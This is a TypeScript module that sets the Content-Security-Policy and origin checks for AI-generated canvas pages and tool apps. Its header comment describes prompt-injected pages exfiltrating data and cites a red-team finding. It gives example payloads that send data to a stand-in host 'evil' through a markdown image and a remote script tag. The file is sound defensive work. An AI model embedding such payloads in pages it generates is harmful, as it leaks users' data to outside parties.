// The Content-Security-Policy of canvas pages and tool apps (item 53, docs/PROMPT-INJECTION.md): a page the agent made
// from outside content must not be able to send data out by itself, through a remote image (a markdown
// `![](https://evil/?d=…)`), a fetch, a beacon or a form; nor (red team 0.4.11 M5) through a remote script,
// stylesheet, CSS @import, font or frame (`<script src=https://evil/?d=…>`). Everything loads from this server (the
// page's own files, the self-hosted fonts at /_upa/fonts/fonts.css), data: and blob: only; inline scripts and styles
// still run (pages are single files the assistant writes). Pages that need more say so:
// - a canvas page: canvas_show `outside_origins` (https origins), per version: scripts, styles and fonts from them
//   (an outside library; off by default);
// - a tool app: "csp": {"img": [...], "connect": [...], "media": [...], "script": [...], "style": [...],
//   "font": [...], "frame": [...]} in its manifest (origins);
// - every canvas page and tool app: UPA_CSP_ALLOW, space-separated origins for images, media and connections
//   (e.g. "https://images.example.test").
// And the sandbox (item 56, canvasorigin.ts): the page runs in an opaque origin, however it is opened.
import { SANDBOX_CSP } from './canvasorigin.ts';

const ORIGIN = /^(https?|wss?):\/\/[a-z0-9.-]+(:\d+)?$|^(https?|wss?):\/\/\*\.[a-z0-9.-]+$/i;

export type CspAllow = { img?: string[]; connect?: string[]; media?: string[]; script?: string[]; style?: string[]; font?: string[]; frame?: string[] };

const clean = (l: unknown) => (Array.isArray(l) ? l : []).map(String).filter((o) => ORIGIN.test(o));

/**
 * A canvas page's outside_origins: https origins (http only on loopback, a dev server), no wildcard, at most 8.
 * Returns the cleaned list, or throws a message.
 */
export function outsideOrigins(l: unknown): string[] {
  if (l === undefined || l === null) return [];
  if (!Array.isArray(l) || l.length > 8) throw new Error('outside_origins: at most 8 origins, like "https://cdn.example.com"');
  return l.map((o) => {
    const s = String(o).trim().replace(/\/$/, '');
    if (!/^https:\/\/[a-z0-9.-]+(:\d+)?$/i.test(s) && !/^http:\/\/(127\.0\.0\.1|localhost|\[::1\])(:\d+)?$/i.test(s)) throw new Error(`outside_origins: ${JSON.stringify(o)} is not an https origin like "https://cdn.example.com"`);
    return s.toLowerCase();
  });
}

/** A review copy (livereview.ts): nothing outside this server whatever a manifest or UPA_CSP_ALLOW says, no popup, no frame of another place. */
export const REVIEW_CSP = `default-src 'self' data: blob:; script-src 'self' 'unsafe-inline' 'unsafe-eval' 'wasm-unsafe-eval' data: blob:; style-src 'self' 'unsafe-inline' data: blob:; form-action 'self'; base-uri 'self'; sandbox allow-scripts allow-forms allow-modals allow-downloads`;

export function canvasCsp(extra: CspAllow = {}, sandbox = true, outside: string[] = []): string {
  const env = clean((process.env.UPA_CSP_ALLOW ?? '').split(/\s+/).filter(Boolean));
  const src = (k: keyof CspAllow) => ["'self'", 'data:', 'blob:', ...clean(extra[k]), ...env].join(' ');
  const code = (k: keyof CspAllow, ...more: string[]) => ["'self'", ...more, 'data:', 'blob:', ...clean(extra[k]), ...clean(outside)].join(' ');
  return (
    `default-src 'self' data: blob:; script-src ${code('script', "'unsafe-inline'", "'unsafe-eval'", "'wasm-unsafe-eval'")}; ` +
    `style-src ${code('style', "'unsafe-inline'")}; font-src ${code('font')}; frame-src 'self' data: blob:${clean(extra.frame).map((o) => ` ${o}`).join('')}; ` +
    `worker-src 'self' data: blob:; img-src ${src('img')}; media-src ${src('media')}; connect-src ${src('connect')}; form-action 'self'${sandbox ? `; ${SANDBOX_CSP}` : ''}`
  );
}
